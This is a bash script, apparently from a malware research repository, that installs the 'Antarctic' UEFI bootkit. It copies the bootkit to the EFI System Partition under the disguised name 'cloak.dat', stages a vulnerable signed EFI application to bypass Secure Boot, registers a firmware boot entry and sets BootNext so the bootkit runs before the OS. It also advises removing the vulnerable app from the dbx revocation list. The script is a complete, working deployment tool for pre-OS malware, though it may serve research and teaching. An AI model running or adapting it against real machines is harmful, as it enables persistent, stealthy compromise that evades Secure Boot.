#!/usr/bin/env bash



# --------------------------------------------------------------------------------------------------------------------------------------------
# Antarctic Bootkit - Deployment Script
# --------------------------------------------------------------------------------------------------------------------------------------------
# Author:       TheMalwareGuardian
# Description:  Deploys the Antarctic UEFI bootkit to the EFI System Partition.
#               Uses a vulnerable EFI application as the initial execution vector to bypass Secure Boot enforcement and allow the unsigned bootkit to run before the OS boot chain begins.
#
# Usage:        sudo ./EFI_Payload_Installation.sh
# --------------------------------------------------------------------------------------------------------------------------------------------



set -euo pipefail



# --------------------------------------------------------------------------------------------------------------------------------------------
# CONFIGURATION
# --------------------------------------------------------------------------------------------------------------------------------------------

# Path to the compiled Antarctic bootkit EFI binary
ANTARCTIC_EFI="/home/themalwareguardian/Malware/Payloads/EFI/Bootkit/Antarctic.efi"

# Target filename for the Antarctic bootkit on the ESP
ANTARCTIC_ESP_NAME="cloak.dat"

# Path to the vulnerable EFI application used as the execution vector
VULNERABLE_EFI="/home/themalwareguardian/Malware/Payloads/EFI/Vulnerable/VulnerableApp.efi"

# Target filename for the vulnerable app on the ESP
VULNERABLE_ESP_NAME="loader.efi"

# Directory on the ESP where both binaries will be placed
ESP_TARGET_DIR="EFI/ubuntu"

# Boot entry label shown in UEFI firmware boot menu
BOOT_ENTRY_LABEL="Antarctic"



# --------------------------------------------------------------------------------------------------------------------------------------------
# COLORS
# --------------------------------------------------------------------------------------------------------------------------------------------

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'



# --------------------------------------------------------------------------------------------------------------------------------------------
# LOGGING
# --------------------------------------------------------------------------------------------------------------------------------------------

log_info()    { printf "${GREEN}[INFO]${NC}  %s\n" "$1"; }
log_warn()    { printf "${YELLOW}[WARN]${NC}  %s\n" "$1"; }
log_error()   { printf "${RED}[FAIL]${NC}  %s\n" "$1"; }
log_section() { printf "\n${BLUE}[----]${NC}  %s\n\n" "$1"; }



# --------------------------------------------------------------------------------------------------------------------------------------------
# CHECK ROOT
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Checking privileges"

if [[ $EUID -ne 0 ]]; then
	log_error "This script must be run as root."
	exit 1
fi

log_info "Running as root"



# --------------------------------------------------------------------------------------------------------------------------------------------
# CHECK REQUIRED BINARIES
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Checking required tools"

for tool in efibootmgr findmnt lsblk mokutil; do
	if ! command -v "$tool" &>/dev/null; then
		log_error "Required tool not found: $tool"
		log_error "Install with: sudo apt install efibootmgr util-linux mokutil"
		exit 1
	fi
done



# --------------------------------------------------------------------------------------------------------------------------------------------
# CHECK INPUT FILES
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Checking input binaries"

if [[ ! -f "$ANTARCTIC_EFI" ]]; then
	log_error "Antarctic bootkit binary not found $ANTARCTIC_EFI"
	exit 1
fi
log_info "Found Antarctic binary $ANTARCTIC_EFI"

if [[ ! -f "$VULNERABLE_EFI" ]]; then
	log_error "Vulnerable EFI application not found $VULNERABLE_EFI"
	exit 1
fi
log_info "Found vulnerable EFI application $VULNERABLE_EFI"



# --------------------------------------------------------------------------------------------------------------------------------------------
# CHECK SECURE BOOT STATUS
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Checking Secure Boot status"

SB_STATUS=$(mokutil --sb-state 2>/dev/null || echo "unknown")

if echo "$SB_STATUS" | grep -qi "enabled"; then
	log_warn "Secure Boot is ENABLED"
    log_warn "The vulnerable EFI application must be signed or enrolled in MOK/db to execute under Secure Boot. If its hash or signing certificate has been revoked and added to the dbx, the firmware will reject it before execution and the deployment will fail silently at boot time. If you are using a vulnerable EFI application in a controlled research environment, remember to remove its entry from the dbx first."
else
	log_info "Secure Boot is DISABLED or not enforced."
fi



# --------------------------------------------------------------------------------------------------------------------------------------------
# CHECK KERNEL LOCKDOWN STATUS
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Checking Kernel Lockdown status"

LOCKDOWN_PATH="/sys/kernel/security/lockdown"

if [[ -f "$LOCKDOWN_PATH" ]]; then
	LOCKDOWN_STATUS=$(cat "$LOCKDOWN_PATH")
	log_warn "Kernel Lockdown is active ($LOCKDOWN_STATUS)."
else
	log_info "Kernel Lockdown not active."
fi



# --------------------------------------------------------------------------------------------------------------------------------------------
# LOCATE THE EFI SYSTEM PARTITION
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Locating EFI System Partition"

# Find the device node of the ESP by its partition type GUID
ESP_DEVICE=$(lsblk -o NAME,PARTTYPE -rn | grep -i "c12a7328-f81f-11d2-ba4b-00a0c93ec93b" | awk '{print $1}' | head -1)

if [[ -z "$ESP_DEVICE" ]]; then
	log_error "Could not locate ESP by partition type GUID."
	log_error "Is this an EFI system? Check with: lsblk -o NAME,PARTTYPE"
	exit 1
fi

ESP_DEVICE="/dev/$ESP_DEVICE"
log_info "ESP device node $ESP_DEVICE"

# Check if the ESP is already mounted
ESP_MOUNT=$(findmnt -n -o TARGET "$ESP_DEVICE" 2>/dev/null || true)

if [[ -z "$ESP_MOUNT" ]]; then
	# Mount it temporarily
	ESP_MOUNT=$(mktemp -d)
	mount "$ESP_DEVICE" "$ESP_MOUNT"
	log_info "ESP mounted temporarily at $ESP_MOUNT"
	UNMOUNT_ESP=true
else
	log_info "ESP already mounted at $ESP_MOUNT"
	UNMOUNT_ESP=false
fi



# --------------------------------------------------------------------------------------------------------------------------------------------
# CREATE TARGET DIRECTORY ON ESP
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Creating target directory on ESP"

ESP_FULL_DIR="$ESP_MOUNT/$ESP_TARGET_DIR"

mkdir -p "$ESP_FULL_DIR"
log_info "Directory ready $ESP_FULL_DIR"



# --------------------------------------------------------------------------------------------------------------------------------------------
# COPY BINARIES TO ESP
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Copying binaries to ESP"

# Copy the vulnerable EFI application, this is the registered boot entry target
cp "$VULNERABLE_EFI" "$ESP_FULL_DIR/$VULNERABLE_ESP_NAME"
log_info "Vulnerable app deployed $ESP_FULL_DIR/$VULNERABLE_ESP_NAME"

# Copy the Antarctic bootkit, the vulnerable app will locate and execute this
cp "$ANTARCTIC_EFI" "$ESP_FULL_DIR/$ANTARCTIC_ESP_NAME"
log_info "Antarctic bootkit deployed $ESP_FULL_DIR/$ANTARCTIC_ESP_NAME"



# --------------------------------------------------------------------------------------------------------------------------------------------
# REGISTER UEFI BOOT ENTRY
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Registering UEFI boot entry"

# Extract the disk device from the partition device node (strip trailing digit(s))
DISK_DEVICE=$(echo "$ESP_DEVICE" | sed 's/[0-9]*$//')
PARTITION_NUM=$(echo "$ESP_DEVICE" | grep -o '[0-9]*$')

# EFI path
ESP_TARGET_DIR_EFI=$(echo "$ESP_TARGET_DIR" | sed 's|/|\\|g')
EFI_PATH="\\${ESP_TARGET_DIR_EFI}\\${VULNERABLE_ESP_NAME}"

log_info "Disk device:    $DISK_DEVICE"
log_info "Partition:      $PARTITION_NUM"
log_info "EFI path:       $EFI_PATH"
log_info "Boot label:     $BOOT_ENTRY_LABEL"

# Remove any existing entry with the same label to avoid duplicates
EXISTING=$(efibootmgr | grep "$BOOT_ENTRY_LABEL" | grep -o 'Boot[0-9A-F]*' | sed 's/Boot//' || true)
if [[ -n "$EXISTING" ]]; then
	log_warn "Removing existing boot entry $EXISTING"
	efibootmgr --delete-bootnum --bootnum "$EXISTING" > /dev/null
fi

# Create the new boot entry pointing to the vulnerable EFI application
efibootmgr --create --disk "$DISK_DEVICE" --part "$PARTITION_NUM" --label "$BOOT_ENTRY_LABEL" --loader "$EFI_PATH" > /dev/null

log_info "Boot entry '$BOOT_ENTRY_LABEL' registered successfully"

# Set it as the next boot target (one-shot, does not change permanent BootOrder)
BOOT_NUM=$(efibootmgr | grep "$BOOT_ENTRY_LABEL" | grep -o 'Boot[0-9A-F]*' | sed 's/Boot//' | head -1)
efibootmgr --bootnext "$BOOT_NUM" > /dev/null
log_info "BootNext set to $BOOT_NUM ($BOOT_ENTRY_LABEL)"



# --------------------------------------------------------------------------------------------------------------------------------------------
# UNMOUNT ESP IF WE MOUNTED IT
# --------------------------------------------------------------------------------------------------------------------------------------------

if [[ "$UNMOUNT_ESP" == true ]]; then
	umount "$ESP_MOUNT"
	rmdir "$ESP_MOUNT"
	log_info "ESP unmounted"
fi



# --------------------------------------------------------------------------------------------------------------------------------------------
# SUMMARY
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Deployment complete"

log_info "Vulnerable app:   /$ESP_TARGET_DIR/$VULNERABLE_ESP_NAME"
log_info "Antarctic:        /$ESP_TARGET_DIR/$ANTARCTIC_ESP_NAME"
log_info "Boot entry:       $BOOT_ENTRY_LABEL (Boot$BOOT_NUM)"
log_info "BootNext:         $BOOT_NUM will execute on next reboot only"
log_info ""
log_info "Reboot to execute the deployment:"
log_info "  sudo reboot"



# mokutil --sb-state
# cat /sys/kernel/security/lockdown

# --------------------------------------------------------------------------------------------------------------------------------------------
# --------------------------------------------------------------------------------------------------------------------------------------------
